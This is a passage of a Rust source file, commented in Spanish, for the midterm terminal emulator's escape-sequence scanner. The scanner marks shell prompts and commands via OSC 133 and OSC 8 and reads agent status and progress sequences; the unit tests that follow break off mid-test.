//! Intercepta las marcas de integración con la shell (OSC 133) en el flujo de bytes del PTY.
//!
//! Cada prompt se "etiqueta" dentro de la propia rejilla del terminal: al recibir `133;A`
//! abrimos un hipervínculo OSC 8 con un URI interno (`midterm:<id>`) que se cierra al empezar
//! el comando (`133;C`). Así las celdas del prompt y del comando escrito llevan la marca,
//! que viaja con el texto al hacer scroll, al redimensionar (reflow) y al salir del historial.
//!
//! El prompt propio de midterm marca además sus chips (carpeta, rama, cambios) con un OSC
//! privado: `OSC 7717;chip=<tipo>` abre uno y `OSC 7717;chip=` lo cierra. Se traducen a la
//! misma marca con el tipo como sufijo (`midterm:<id>:<tipo>`), así el bloque no pierde la marca.
//!
//! También recoge lo que cuenta el programa en primer plano sobre su trabajo, para el indicador
//! de la pestaña: el estado de Claude Code (`OSC 7501`, que solo lo manda si respondemos a su
//! pregunta `OSC 7501;?`) y la barra de progreso de ConEmu / Windows Terminal (`OSC 9;4`).

#![forbid(unsafe_code)]

use std::io::Write;

pub const MARK_SCHEME: &str = "midterm:";

/// Respuesta a `OSC 7501;?`: Claude Code la espera antes de la de DA1 para publicar su estado.
pub const STATUS_REPLY: &[u8] = b"\x1b]7501;?\x1b\\";

/// Respuesta a XTVERSION (`CSI > q`): nombre y versión del terminal. Claude Code solo pregunta si
/// hay actualizaciones sincronizadas (DECRQM 2026) cuando el terminal se ha presentado así.
pub const VERSION_REPLY: &[u8] = concat!("\x1bP>|midterm ", env!("CARGO_PKG_VERSION"), "\x1b\\").as_bytes();

/// Estado de una tarea según `OSC 7501` (Claude Code).
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum ProgramState {
    Working,
    /// Espera al usuario: un permiso, una pregunta, el login…
    Blocked,
    /// Turno terminado bien.
    Done,
    Error,
    /// En reposo (o un estado que no conocemos).
    Idle,
}

/// Bloque (y tipo de chip, si lo hay) de una marca interna `midterm:<id>[:<chip>]`.
pub fn parse_mark(uri: &str) -> Option<(u64, Option<&str>)> {
    let rest = uri.strip_prefix(MARK_SCHEME)?;
    match rest.split_once(':') {
        Some((id, chip)) => Some((id.parse().ok()?, Some(chip))),
        None => Some((rest.parse().ok()?, None)),
    }
}

#[derive(Debug, Clone, PartialEq)]
pub enum ScanEvent {
    #[cfg(windows)]
    Directory(std::path::PathBuf),
    PromptStart(u64),
    // `133;B`: aquí empieza lo que escribe el usuario. `at` es la posición en `out` en ese momento,
    // para leer el cursor justo ahí aunque en el mismo trozo venga más salida.
    InputStart {
        id: u64,
        at: usize,
    },
    // `133;C`: empieza el comando. `at`, como en `InputStart`: lo anterior es de la shell.
    CommandStart {
        id: u64,
        command: Option<String>,
        /// La orden es la que se ejecutó, sin cambios (ver `decode_command`): se puede repetir.
        exact: bool,
        at: usize,
    },
    // El comando empieza por espacio: con HIST_IGNORE_SPACE no va al historial (ni al menú de ↑).
    Private(u64),
    CommandEnd {
        id: u64,
        exit: Option<i32>,
    },
    /// `OSC 7501;?`: hay que contestar con `STATUS_REPLY`.
    StatusQuery,
    /// XTVERSION (`CSI > q` o `CSI > 0 q`): hay que contestar con `VERSION_REPLY`.
    VersionQuery,
    /// `OSC 7501;state=…`: estado de una tarea; `task` vacío es la sesión principal.
    Status {
        task: String,
        state: ProgramState,
        /// Datos para el panel de agentes, si los manda: quién es (`app=claude-code`), qué hace
        /// (`msg=`, en base64) y qué espera (`kind=permission`…).
        info: StatusInfo,
    },
    /// `OSC 7501;state=clear`: olvida una tarea o, sin `id`, todas.
    StatusClear(Option<String>),
    /// `OSC 9;4;<estado>`: hay una barra de progreso en marcha (1 normal, 3 indeterminada).
    Progress(bool),
}

#[derive(Debug, Clone, Default, PartialEq)]
pub struct StatusInfo {
    pub app: Option<String>,
    pub msg: Option<String>,
    pub kind: Option<String>,
}

#[derive(Debug, Clone, Copy, PartialEq)]
enum State {
    Ground,
    Esc,
    EscInter,
    Csi,
    Osc,
    OscEsc,
    Str,
    StrEsc,
}

/// Lo que se guarda de un OSC: un título o un enlace no llegan ni de lejos.
const MAX_OSC: usize = 16 * 1024;
/// Lo que cabe en una copia al portapapeles (OSC 52), en base64: unos 6 MB de texto.
const MAX_COPY: usize = 8 * 1024 * 1024;

/// Lo que cabe en la orden de un bloque (OSC 133): un script pegado en el prompt.
const MAX_COMMAND: usize = 1024 * 1024;

/// Lo más que puede ocupar el OSC que empieza por `osc`.
fn osc_limit(osc: &[u8]) -> usize {
    if osc.starts_with(b"52;") {
        MAX_COPY
    } else if osc.starts_with(b"133;") {
        MAX_COMMAND
    } else {
        MAX_OSC
    }
}

pub struct Scanner {
    state: State,
    osc: Vec<u8>,
    osc_overflow: bool,
    mark_open: bool,
    /// Ha pasado hacia el terminal algún hipervínculo con una marca (ver `take_marked`).
    marked: bool,
    next_id: u64,
    current: u64,
    chips: u64,
    /// Los primeros bytes de la CSI en curso (parámetros e intermedios) y cuántos lleva en
    /// total: basta para reconocer XTVERSION aunque llegue partida entre dos trozos.
    csi: [u8; 3],
    csi_len: usize,
    /// La clave con que la integración firma la orden de `133;C` (`k=…;cmdline_url=…`). Con clave, una
    /// orden sin ella (la de un fichero que se muestra, la de otra máquina) no se cree; sin clave
    /// (`new`: pruebas, repeticiones) se acepta cualquiera.
    key: Option<Vec<u8>>,
}

impl Default for Scanner {
    fn default() -> Self {
        Scanner::new()
    }
}

impl Scanner {
    pub fn new() -> Scanner {
        Scanner {
            state: State::Ground,
            osc: Vec::new(),
            osc_overflow: false,
            mark_open: false,
            marked: false,
            next_id: 1,
            current: 0,
            chips: 0,
            csi: [0; 3],
            csi_len: 0,
            key: None,
        }
    }

    /// Un escáner que solo acepta las órdenes firmadas con `key` (la de la shell del panel).
    pub fn with_key(key: Vec<u8>) -> Scanner {
        Scanner { key: Some(key), ..Scanner::new() }
    }

    fn csi_push(&mut self, bytes: &[u8]) {
        let at = self.csi_len.min(self.csi.len());
        let n = bytes.len().min(self.csi.len() - at);
        self.csi[at..at + n].copy_from_slice(&bytes[..n]);
        self.csi_len = self.csi_len.saturating_add(bytes.len());
    }

    /// Ha terminado una CSI con `final`: ¿era XTVERSION?
    fn csi_end(&mut self, params: &[u8], final_byte: u8, events: &mut Vec<ScanEvent>) {
        if final_byte != b'q' {
            return;
        }
        self.csi_push(params);
        let params = &self.csi[..self.csi_len.min(self.csi.len())];
        if self.csi_len <= 2 && matches!(params, b">" | b">0") {
            events.push(ScanEvent::VersionQuery);
        }
    }

    /// El primer bloque será `id` (los anteriores vuelven de la sesión guardada con sus marcas).
    pub fn start_at(&mut self, id: u64) {
        self.next_id = id.max(1);
    }

    /// El lote para el parser del PTY. También con colores y movimientos de cursor se
    /// puede entregar directamente la entrada cuando no hay nada que reescribir.
    #[inline(always)]
    pub fn filtered<'a>(&mut self, input: &'a [u8], out: &'a mut Vec<u8>, events: &mut Vec<ScanEvent>) -> &'a [u8] {
        out.clear();
        let from = if self.state == State::Ground {
            let Some(esc) = memchr::memchr(0x1b, input) else { return input };
            self.state = State::Esc;
            esc + 1
        } else {
            0
        };
        let tail = self.scan(input, from, out, events);
        if out.is_empty() {
            return tail;
        }
        out.extend_from_slice(tail);
        out
    }

    /// Escanea `input` volcando siempre toda la salida en `out` (útil en pruebas).
    pub fn feed(&mut self, input: &[u8], out: &mut Vec<u8>, events: &mut Vec<ScanEvent>) {
        let tail = self.scan(input, 0, out, events);
        out.extend_from_slice(tail);
    }

    /// Solo vuelca el tramo pendiente antes de un OSC, para que las posiciones de los
    /// eventos incluyan todo lo anterior. Devuelve el último tramo sin copiarlo.
    fn scan<'a>(&mut self, input: &'a [u8], mut i: usize, out: &mut Vec<u8>, events: &mut Vec<ScanEvent>) -> &'a [u8] {
        let mut start = 0;
        while i < input.len() {
            let rest = &input[i..];
            match self.state {
                // Texto: todo lo que no sea ESC pasa tal cual.
                State::Ground => match memchr::memchr(0x1b, rest) {
                    Some(n) => {
                        self.state = State::Esc; // ESC retenido hasta saber qué viene
                        i += n + 1;
                    },
                    None => break,
                },
                State::Esc => {
                    let b = rest[0];
                    // Si el ESC venía del lote anterior o cerró un OSC sin ST, no está en
                    // el tramo pendiente y hay que devolverlo aquí salvo si abre otro OSC.
                    if i == start && b != b']' {
                        out.push(0x1b);
                    }
                    match b {
                        b']' => {
                            if i > start {
                                out.extend_from_slice(&input[start..i - 1]);
                            }
                            start = i + 1;
                            self.state = State::Osc;
                            self.osc.clear();
                            self.osc_overflow = false;
                        },
                        b'[' => {
                            self.state = State::Csi;
                            self.csi_len = 0;
                        },
                        b'P' | b'X' | b'^' | b'_' => self.state = State::Str,
                        0x1b => {},
                        0x20..=0x2f => self.state = State::EscInter,
                        _ => self.state = State::Ground,
                    }
                    i += 1;
                },
                // Secuencia de control: hasta su byte final, o hasta un ESC que la corta.
                State::Csi | State::EscInter => {
                    let first_final = if self.state == State::Csi { 0x40 } else { 0x30 };
                    match rest.iter().position(|&b| b == 0x1b || (first_final..=0x7e).contains(&b)) {
                        Some(n) if rest[n] == 0x1b => {
                            self.state = State::Esc;
                            i += n + 1;
                        },
                        Some(n) => {
                            if self.state == State::Csi {
                                self.csi_end(&rest[..n], rest[n], events);
                            }
                            self.state = State::Ground;
                            i += n + 1;
                        },
                        None => {
                            if self.state == State::Csi {
                                self.csi_push(rest);
                            }
                            break;
                        },
                    }
                },
                // OSC: se guarda (hasta su tope) y se decide al terminar si es nuestro.
                State::Osc => {
                    let end = memchr::memchr2(0x07, 0x1b, rest);
                    self.osc_push(&rest[..end.unwrap_or(rest.len())]);
                    let Some(n) = end else { return &[] };
                    if rest[n] == 0x07 {
                        self.finish_osc(true, out, events);
                        self.state = State::Ground;
                    } else {
                        self.state = State::OscEsc;
                    }
                    i += n + 1;
                    start = i;
                },
                State::OscEsc => {
                    self.finish_osc(false, out, events);
                    if rest[0] == b'\\' {
                        self.state = State::Ground;
                        i += 1;
                    } else {
                        // ESC que no es ST: cierra el OSC y empieza otra secuencia con este byte.
                        self.state = State::Esc;
                    }
                    start = i;
                },
                // DCS, SOS, PM, APC: pasan enteros hasta su ST (o BEL).
                State::Str => match memchr::memchr2(0x07, 0x1b, rest) {
                    Some(n) => {
                        self.state = if rest[n] == 0x1b { State::StrEsc } else { State::Ground };
                        i += n + 1;
                    },
                    None => break,
                },
                State::StrEsc => {
                    self.state = if rest[0] == b'\\' { State::Ground } else { State::Str };
                    i += 1;
                },
            }
        }
        // El último ESC espera al primer byte del siguiente lote.
        let end = input.len().saturating_sub(usize::from(self.state == State::Esc));
        &input[start..end]
    }

    /// Guarda un tramo del OSC en curso. El tope depende de cómo empieza, y el principio puede
    /// llegar en este mismo tramo: se llena el de siempre y se vuelve a mirar.
    fn osc_push(&mut self, mut body: &[u8]) {
        while !body.is_empty() {
            let room = osc_limit(&self.osc) - self.osc.len();
            if room == 0 {
                self.osc_overflow = true;
                return;
            }
            let (now, rest) = body.split_at(body.len().min(room));
            self.osc.extend_from_slice(now);
            body = rest;
        }
    }

    fn finish_osc(&mut self, bel: bool, out: &mut Vec<u8>, events: &mut Vec<ScanEvent>) {
        // Los manejadores cambian las marcas. Préstales el contenido sin duplicarlo y
        // recupera el mismo buffer para la siguiente secuencia.
        let osc = std::mem::take(&mut self.osc);
        self.emit_osc(&osc, bel, out, events);
        // Una copia enorme no deja el buffer ocupado para siempre.
        if osc.capacity() <= 4 * MAX_OSC {
            self.osc = osc;
        }
    }

    fn emit_osc(&mut self, osc: &[u8], bel: bool, out: &mut Vec<u8>, events: &mut Vec<ScanEvent>) {
        if !self.osc_overflow {
            if let Some(rest) = osc.strip_prefix(b"133;") {
                self.handle_133(rest, out, events);
                return;
            }
            if let Some(rest) = osc.strip_prefix(b"7717;") {
                self.handle_chip(rest, out);
                return;
            }
            if let Some(rest) = osc.strip_prefix(b"7501;") {
                events.extend(parse_status(rest));
                return;
            }
            if let Some(rest) = osc.strip_prefix(b"9;4").filter(|r| r.is_empty() || r[0] == b';') {
                let state = rest.get(1..).unwrap_or(&[]).split(|b| *b == b';').next().unwrap_or(&[]);
                events.push(ScanEvent::Progress(matches!(state, b"1" | b"3")));
                return;
            }
        }
        // Una orden que no cabe: el bloque empieza igual, sin texto.
        if self.osc_overflow && osc.starts_with(b"133;") {
            self.handle_133(&osc[4..5], out, events);
            return;
        }
        // Una copia cortada no es lo que se quería copiar: antes de dejar a medias el
        // portapapeles, se queda como estaba.
        if self.osc_overflow && osc.starts_with(b"52;") {
            return;
        }
        // Un OSC 8 ajeno con nuestro esquema también marcaría celdas.
        if osc.starts_with(b"8;") && osc.windows(MARK_SCHEME.len()).any(|w| w == MARK_SCHEME.as_bytes()) {
            self.marked = true;
        }
        out.extend_from_slice(b"\x1b]");
        out.extend_from_slice(osc);
        if bel {
            out.push(0x07);
        } else {
            out.extend_from_slice(b"\x1b\\");
        }
    }

    fn close_mark(&mut self, out: &mut Vec<u8>) {
        if self.mark_open {
            out.extend_from_slice(b"\x1b]8;;\x1b\\");
            self.mark_open = false;
        }
    }

    fn open_mark(&mut self, out: &mut Vec<u8>) {
        let id = self.current;
        let _ = write!(out, "\x1b]8;id=mt{id};{MARK_SCHEME}{id}\x1b\\");
        self.mark_open = true;
        self.marked = true;
    }

    /// ¿Ha salido hacia el terminal, desde la última vez que se preguntó, algún hipervínculo con
    /// una marca? Lo que se escriba después puede llevarla (ver `blocks::MarkWatch`).
    pub fn take_marked(&mut self) -> bool {
        std::mem::take(&mut self.marked)
    }

    /// Chip del prompt. Fuera de un prompt marcado se descarta (no hay bloque al que pegarlo).
    fn handle_chip(&mut self, payload: &[u8], out: &mut Vec<u8>) {
        if !self.mark_open {
            return;
        }
        let mut kind = payload
            .strip_prefix(b"chip=")
            .unwrap_or(&[])
            .iter()
            .copied()
            .filter(|b| b.is_ascii_alphanumeric() || *b == b'-')
            .take(64)
            .peekable();
        if kind.peek().is_none() {
            self.open_mark(out);
        } else {
            // Un id distinto por chip: dos chips iguales seguidos no se funden en uno.
            self.chips += 1;
            let (id, n) = (self.current, self.chips);
            let _ = write!(out, "\x1b]8;id=mt{id}c{n};{MARK_SCHEME}{id}:");
            out.extend(kind);
            out.extend_from_slice(b"\x1b\\");
            self.marked = true;
        }
    }

    fn handle_133(&mut self, payload: &[u8], out: &mut Vec<u8>, events: &mut Vec<ScanEvent>) {
        let kind = payload.first().copied().unwrap_or(0);
        let args = payload.get(1..).unwrap_or(&[]).strip_prefix(b";").unwrap_or(&[]);
        match kind {
            b'A' => {
                self.close_mark(out);
                let id = self.next_id;
                self.next_id += 1;
                self.current = id;
                self.open_mark(out);
                #[cfg(windows)]
                if let Some((key, path)) = args
                    .strip_prefix(b"k=")
                    .and_then(|s| std::str::from_utf8(s).ok())
                    .and_then(|s| s.split_once(";cwd="))
                {
                    if self.key.as_deref() == Some(key.as_bytes())
                        && std::path::Path::new(path).is_absolute()
                        && !path.contains(char::is_control)
                    {
                        events.push(ScanEvent::Directory(path.into()));
                    }
                }
                events.push(ScanEvent::PromptStart(id));
            },
            // Solo dentro de un prompt marcado: la marca sigue abierta para el comando que se escriba.
            b'B' if self.mark_open => events.push(ScanEvent::InputStart { id: self.current, at: out.len() }),
            b'C' => {
                self.close_mark(out);
                let mut command = None;
                let mut private = false;
                let mut exact = false;
                let mut signed = self.key.is_none();
                for part in split_once_each(args) {
                    if let Some(k) = part.strip_prefix(b"k=") {
                        let k = k.split(|&b| b == b';').next().unwrap_or_default();
                        signed |= self.key.as_deref() == Some(k);
                        continue;
                    }
                    let raw = match (part.strip_prefix(b"cmdline_url="), part.strip_prefix(b"cmd=")) {
                        (Some(url), _) => {
                            exact = true;
                            percent_decode(url)
                        },
                        // Las integraciones de antes (un fish sin actualizar) cambian los saltos de
                        // línea por espacios: sirve para enseñarla, no para repetirla.
                        (None, Some(cmd)) => cmd.to_vec(),
                        (None, None) => continue,
                    };
                    if signed {
                        private = matches!(raw.first(), Some(b' ' | b'\t'));
                        let text = String::from_utf8_lossy(&raw);
                        exact &= matches!(text, std::borrow::Cow::Borrowed(_));
                        command = Some(trim_command(&text).to_string());
                    }
                    break;
                }
                exact &= command.is_some();
                events.push(ScanEvent::CommandStart { id: self.current, command, exact, at: out.len() });
                if private {
                    events.push(ScanEvent::Private(self.current));
                }
            },
            b'D' => {
                self.close_mark(out);
                let exit = std::str::from_utf8(args)
                    .ok()
                    .and_then(|s| s.split(';').next())
                    .and_then(|s| s.trim().parse().ok());
                events.push(ScanEvent::CommandEnd { id: self.current, exit });
            },
            _ => {}, // el resto se ignora
        }
    }
}

/// Deshace el `%XX` con que la integración manda los caracteres de control y el propio `%`.
fn percent_decode(v: &[u8]) -> Vec<u8> {
    let hex = |b: Option<&u8>| b.and_then(|&b| (b as char).to_digit(16)).map(|d| d as u8);
    let mut out = Vec::with_capacity(v.len());
    let mut i = 0;
    while let Some(&b) = v.get(i) {
        match (b, hex(v.get(i + 1)), hex(v.get(i + 2))) {
            (b'%', Some(hi), Some(lo)) => {
                out.push(hi << 4 | lo);
                i += 3;
            },
            _ => {
                out.push(b);
                i += 1;
            },
        }
    }
    out
}

/// La orden sin los espacios de alrededor, que no cambian lo que hace. Los del final sí pueden
/// hacerlo si van detrás de una barra (`cd mi\ `) o cierran varias líneas (un heredoc).
fn trim_command(cmd: &str) -> &str {
    let trimmed = cmd.trim();
    if trimmed.ends_with('\\') || trimmed.contains('\n') {
        cmd.trim_start()
    } else {
        trimmed
    }
}

/// `?` (pregunta) o `state=<estado>[:id=<tarea>][:clave=valor…]`. De lo demás se guarda quién
/// es, qué hace y qué espera (para el panel de agentes).
fn parse_status(payload: &[u8]) -> Option<ScanEvent> {
    if payload.first() == Some(&b'?') {
        return Some(ScanEvent::StatusQuery);
    }
    let (mut state, mut task, mut info) = (None, String::new(), StatusInfo::default());
    // Un salto de línea separa dos órdenes y un tabulador dos palabras: quitarlos sin más metería la
    // segunda en el comentario de la primera (`ls # todo`) o las juntaría.
    let text = |v: &[u8]| {
        let s = String::from_utf8_lossy(v);
        let s = s.trim().chars().map(|c| match c {
            '\n' => '⏎',
            '\t' => '⇥',
            _ => c,
        });
        // Ni los que cambian el sentido del texto: la orden se leería en otro orden.
        let bidi = |c: char| matches!(c, '\u{61c}' | '\u{200e}' | '\u{200f}' | '\u{202a}'..='\u{202e}' | '\u{2066}'..='\u{2069}');
        let s: String = s.filter(|c| !c.is_control() && !bidi(*c)).take(500).collect();
        (!s.trim().is_empty()).then(|| s.trim().to_string())
    };
    for field in payload.split(|b| *b == b':') {
        if let Some(v) = field.strip_prefix(b"state=") {
            state = Some(v);
        } else if let Some(v) = field.strip_prefix(b"id=") {
            task = String::from_utf8_lossy(v).into_owned();
        } else if let Some(v) = field.strip_prefix(b"app=") {
            info.app = text(v);
        } else if let Some(v) = field.strip_prefix(b"kind=") {
            info.kind = text(v);
        } else if let Some(v) = field.strip_prefix(b"msg=") {
            info.msg = base64(v).and_then(|d| text(&d));
        }
    }
    let state = match state? {
        b"clear" => return Some(ScanEvent::StatusClear((!task.is_empty()).then_some(task))),
        b"working" => ProgramState::Working,
        b"blocked" => ProgramState::Blocked,
        b"done" => ProgramState::Done,
        b"error" => ProgramState::Error,
        _ => ProgramState::Idle,
    };
    Some(ScanEvent::Status { task, state, info })
}

/// Base64 estándar (con o sin `=` al final). None si no lo es.
fn base64(v: &[u8]) -> Option<Vec<u8>> {
    let val = |c: u8| -> Option<u32> {
        Some(match c {
            b'A'..=b'Z' => c - b'A',
            b'a'..=b'z' => c - b'a' + 26,
            b'0'..=b'9' => c - b'0' + 52,
            b'+' | b'-' => 62,
            b'/' | b'_' => 63,
            _ => return None,
        } as u32)
    };
    let v: Vec<u8> = v.iter().copied().filter(|&c| c != b'=').collect();
    let mut out = Vec::with_capacity(v.len() * 3 / 4);
    for chunk in v.chunks(4) {
        let mut n = 0u32;
        for (i, &c) in chunk.iter().enumerate() {
            n |= val(c)? << (18 - 6 * i);
        }
        let bytes = [(n >> 16) as u8, (n >> 8) as u8, n as u8];
        match chunk.len() {
            4 => out.extend_from_slice(&bytes),
            3 => out.extend_from_slice(&bytes[..2]),
            2 => out.push(bytes[0]),
            _ => return None,
        }
    }
    Some(out)
}

/// La orden va siempre al final y puede contener ';', así que devolvemos el resto desde cada ';'.
fn split_once_each(args: &[u8]) -> impl Iterator<Item = &[u8]> {
    std::iter::once(args).chain(memchr::memchr_iter(b';', args).map(|i| &args[i + 1..]))
}

#[cfg(test)]
impl Scanner {
    /// La versión byte a byte de `feed`, tal como era: referencia para `matches_reference`.
    fn feed_reference(&mut self, input: &[u8], out: &mut Vec<u8>, events: &mut Vec<ScanEvent>) {
        let mut i = 0;
        while i < input.len() {
            if self.state == State::Ground {
                // Camino rápido: copia de golpe todo lo que no sea ESC.
                let start = i;
                while i < input.len() && input[i] != 0x1b {
                    i += 1;
                }
                out.extend_from_slice(&input[start..i]);
                if i < input.len() {
                    self.state = State::Esc; // ESC retenido hasta saber qué viene
                    i += 1;
                }
                continue;
            }
            let b = input[i];
            match self.state {
                State::Ground => unreachable!(),
                State::Esc => match b {
                    b']' => {
                        self.state = State::Osc;
                        self.osc.clear();
                        self.osc_overflow = false;
                    },
                    b'[' => {
                        out.extend_from_slice(b"\x1b[");
                        self.state = State::Csi;
                    },
                    b'P' | b'X' | b'^' | b'_' => {
                        out.push(0x1b);
                        out.push(b);
                        self.state = State::Str;
                    },
                    0x1b => out.push(0x1b),
                    0x20..=0x2f => {
                        out.push(0x1b);
                        out.push(b);
                        self.state = State::EscInter;
                    },
                    _ => {
                        out.push(0x1b);
                        out.push(b);
                        self.state = State::Ground;
                    },
                },
                State::EscInter => {
                    if b == 0x1b {
                        self.state = State::Esc;
                    } else {
                        out.push(b);
                        if (0x30..=0x7e).contains(&b) {
                            self.state = State::Ground;
                        }
                    }
                },
                State::Csi => {
                    if b == 0x1b {
                        self.state = State::Esc;
                    } else {
                        out.push(b);
                        if (0x40..=0x7e).contains(&b) {
                            self.state = State::Ground;
                        }
                    }
                },
                State::Osc => match b {
                    0x07 => {
                        self.finish_osc(true, out, events);
                        self.state = State::Ground;
                    },
                    0x1b => self.state = State::OscEsc,
                    _ => {
                        if self.osc.len() < osc_limit(&self.osc) {
                            self.osc.push(b);
                        } else {
                            self.osc_overflow = true;
                        }
                    },
                },
                State::OscEsc => {
                    self.finish_osc(false, out, events);
                    if b == b'\\' {
                        self.state = State::Ground;
                    } else {
                        // ESC que no es ST: cierra el OSC y empieza otra secuencia.
                        self.state = State::Esc;
                        continue; // reprocesa este byte en estado Esc
                    }
                },
                State::Str => {
                    out.push(b);
                    if b == 0x1b {
                        self.state = State::StrEsc;
                    } else if b == 0x07 {
                        self.state = State::Ground;
                    }
                },
                State::StrEsc => {
                    out.push(b);
                    self.state = if b == b'\\' { State::Ground } else { State::Str };
                },
            }
            i += 1;
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    /// `feed` (por tramos) da exactamente lo mismo que la versión byte a byte, con cualquier
    /// mezcla de secuencias y partida por cualquier sitio.
    #[test]
    fn matches_reference() {
        const PIECES: &[&[u8]] = &[
            b"\x1b",
            b"\x1b",
            b"\x1b",
            b"]",
            b"[",
            b"\\",
            b"\x07",
            b"P",
            b"X",
            b"^",
            b"_",
            b"(",
            b"B",
            b"m",
            b";",
            b"0",
            b"hola",
            b" ",
            b"\r\n",
            b"133;A",
            b"133;B",
            b"133;C;cmd=ls",
            b"133;C;cmdline_url=a%0Ab%",
            b"133;D;1",
            b"7717;chip=git",
            b"7717;chip=",
            b"7501;?",
            b"7501;state=working",
            b"9;4;1",
            b"8;;http://x",
            b"8;;",
            b"31",
            b"?25h",
            b"\xc3\xb1",
            b"\x00",
        ];
        let mut seed = 0x9e3779b97f4a7c15u64;
        let mut rnd = move |n: usize| {
            seed ^= seed << 13;
            seed ^= seed >> 7;
            seed ^= seed << 17;
            (seed % n as u64) as usize
        };
        for _ in 0..2000 {
            let mut input = Vec::new();
            for _ in 0..rnd(40) + 1 {
                input.extend_from_slice(PIECES[rnd(PIECES.len())]);
            }
            // Algún OSC enorme, para los topes.
            if rnd(200) == 0 {
                input.extend_from_slice(if rnd(2) == 0 { b"\x1b]0;" } else { b"\x1b]52;c;" });
                input.extend(std::iter::repeat_n(b'x', MAX_OSC + rnd(40)));
                input.extend_from_slice(b"\x07fin");
            }
            let (mut a, mut b) = (Scanner::new(), Scanner::new());
            let (mut out_a, mut out_b, mut ev_a, mut ev_b) = (Vec::new(), Vec::new(), Vec::new(), Vec::new());
            let mut at = 0;
            while at < input.len() {
                let n = (rnd(12) + 1).min(input.len() - at);
                let chunk = &input[at..at + n];
                out_b.clear();
                let got = a.filtered(chunk, &mut out_a, &mut ev_a);
                b.feed_reference(chunk, &mut out_b, &mut ev_b);
                assert_eq!(got, &out_b, "entrada: {:?}", String::from_utf8_lossy(chunk));
                at += n;
            }
            assert_eq!(ev_a, ev_b, "entrada: {:?}", String::from_utf8_lossy(&input));
            assert_eq!((a.state, a.mark_open, a.osc_overflow), (b.state, b.mark_open, b.osc_overflow));
        }
    }

    fn run(chunks: &[&[u8]]) -> (Vec<u8>, Vec<ScanEvent>) {
        let mut s = Scanner::new();
        let mut out = Vec::new();
        let mut ev = Vec::new();
        for c in chunks {
            s.feed(c, &mut out, &mut ev);
        }
        (out, ev)
    }

    #[test]
    fn ansi_is_borrowed_and_split_escapes_keep_offsets() {
        let input = b"\x1b[32mverde\x1b[0m\x1b[>0q\x1b[3;4H\x1bPabc\x1b\\";
        let (mut out, mut events) = (Vec::new(), Vec::new());
        let got = Scanner::new().filtered(input, &mut out, &mut events);
        assert!(std::ptr::eq(got, input.as_slice()));
        assert_eq!(events, [ScanEvent::VersionQuery]);

        let stream = b"\x1b]133;A\x07\x1b[32m$ \x1b]133;B\x1b\\ls\x1b]133;C;cmd=ls;pwd\x07\x1b]9;4;1\x1b[0mfin";
        for at in 0..=stream.len() {
            let (mut s, mut reference) = (Scanner::new(), Scanner::new());
            for chunk in [&stream[..at], &[], &stream[at..]] {
                let (mut bytes, mut expected) = (Vec::new(), Vec::new());
                reference.feed_reference(chunk, &mut bytes, &mut expected);
                events.clear();
                assert_eq!(s.filtered(chunk, &mut out, &mut events), bytes, "corte {at}");
                assert_eq!(events, expected, "corte {at}");
            }
        }
    }

    #[test]
    fn passthrough() {
        let input = b"hola \x1b[31mrojo\x1b[0m \x1b]0;titulo\x07 \x1b(B fin \x1bPq#0\x1b\\";
        let (out, ev) = run(&[input]);
        assert_eq!(out, input.to_vec());
        assert!(ev.is_empty());
    }

    #[test]
    fn large_copies_arrive_whole_or_not_at_all() {
        let copy = |n: usize| [b"\x1b]52;c;".as_slice(), &vec![b'Q'; n], b"\x07"].concat();
        for n in [MAX_OSC - 5, MAX_OSC, 1024 * 1024, MAX_COPY - 5] {
            let input = copy(n);
            assert!(run(&[&input]).0 == input, "{n}");
            assert!(run(&input.chunks(65_536).collect::<Vec<_>>()).0 == input, "{n} en trozos");
        }
        assert_eq!(run(&[b"a", &copy(MAX_COPY), b"b"]).0, b"ab");
        // Lo demás conserva el tope de siempre.
        let title = [b"\x1b]0;".as_slice(), &vec![b'x'; MAX_OSC], b"\x07"].concat();
        assert_eq!(run(&[&title]).0.len(), MAX_OSC + 3);
    }

    #[test]
    fn prompt_and_command() {
        let (out, ev) = run(&[b"\x1b]133;A\x07$ ls\r\n\x1b]133;C;cmd=ls -la; echo hi\x07files\r\n\x1b]133;D;2\x07"]);
        let command_at = "\x1b]8;id=mt1;midterm:1\x1b\\$ ls\r\n\x1b]8;;\x1b\\".len();
        let s = String::from_utf8(out).unwrap();
        assert_eq!(s, "\x1b]8;id=mt1;midterm:1\x1b\\$ ls\r\n\x1b]8;;\x1b\\files\r\n");
        assert_eq!(
            ev,
            vec![
                ScanEvent::PromptStart(1),
                ScanEvent::CommandStart {
                    id: 1,
                    command: Some("ls -la; echo hi".into()),
                    exact: false,
                    at: command_at
                },
                ScanEvent::CommandEnd { id: 1, exit: Some(2) },
            ]
        );
    }

    #[test]
    fn split_across_chunks() {
        let (out, ev) = run(&[b"x\x1b", b"]13", b"3;A\x1b", b"\\y\x1b[3", b"1m"]);
        let s = String::from_utf8(out).unwrap();
        assert_eq!(s, "x\x1b]8;id=mt1;midterm:1\x1b\\y\x1b[31m");
        assert_eq!(ev, vec![ScanEvent::PromptStart(1)]);
    }

    #[test]
    fn new_prompt_closes_previous_mark() {
        let (out, _) = run(&[b"\x1b]133;A\x07a\x1b]133;A\x07b"]);
        let s = String::from_utf8(out).unwrap();
        assert_eq!(s, "\x1b]8;id=mt1;midterm:1\x1b\\a\x1b]8;;\x1b\\\x1b]8;id=mt2;midterm:2\x1b\\b");
    }

    #[test]
    fn input_start_and_private_command() {
        // B fuera de un prompt no cuenta; dentro, apunta al final de lo emitido hasta ahí.
        let (out, ev) = run(&[b"\x1b]133;B\x07\x1b]133;A\x07$ \x1b]133;B\x07ls\x1b]133;C;cmd= secreto\x07"]);
        let prompt_end = "\x1b]8;id=mt1;midterm:1\x1b\\$ ".len();
        let command_at = "\x1b]8;id=mt1;midterm:1\x1b\\$ ls\x1b]8;;\x1b\\".len();
        assert_eq!(String::from_utf8(out).unwrap(), "\x1b]8;id=mt1;midterm:1\x1b\\$ ls\x1b]8;;\x1b\\");
        assert_eq!(
            ev,
            vec![
                ScanEvent::PromptStart(1),
                ScanEvent::InputStart { id: 1, at: prompt_end },
                ScanEvent::CommandStart { id: 1, command: Some("secreto".into()), exact: false, at: command_at },
                ScanEvent::Private(1),
            ]
        );
    }

    #[cfg(windows)]
    #[test]
    fn only_a_signed_absolute_directory_updates_the_pane() {
        let mut s = Scanner::with_key(b"c0ffee".to_vec());
        let (mut out, mut ev) = (Vec::new(), Vec::new());
        for prompt in [
            "k=bad;cwd=C:\\untrusted",
